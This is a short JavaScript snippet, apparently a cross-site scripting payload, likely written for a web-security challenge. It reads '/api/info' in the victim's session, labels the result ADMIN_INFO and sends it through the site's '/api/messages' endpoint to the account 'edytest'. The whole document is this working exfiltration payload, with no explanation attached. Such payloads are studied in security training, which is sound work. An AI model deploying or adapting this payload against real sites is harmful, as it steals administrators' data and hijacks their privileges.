(() => {
  let resultado = "";

  try {
    const info = new XMLHttpRequest();
    info.open("GET", "/api/info", false);
    info.send();

    resultado = "ADMIN_INFO=" + info.responseText;
  } catch (error) {
    resultado = "ERROR_INFO=" + error;
  }

  const enviar = new XMLHttpRequest();
  enviar.open("POST", "/api/messages", false);
  enviar.setRequestHeader("Content-Type", "application/json");

  enviar.send(JSON.stringify({
    to: "edytest",
    message: resultado,
    url: ""
  }));
})();
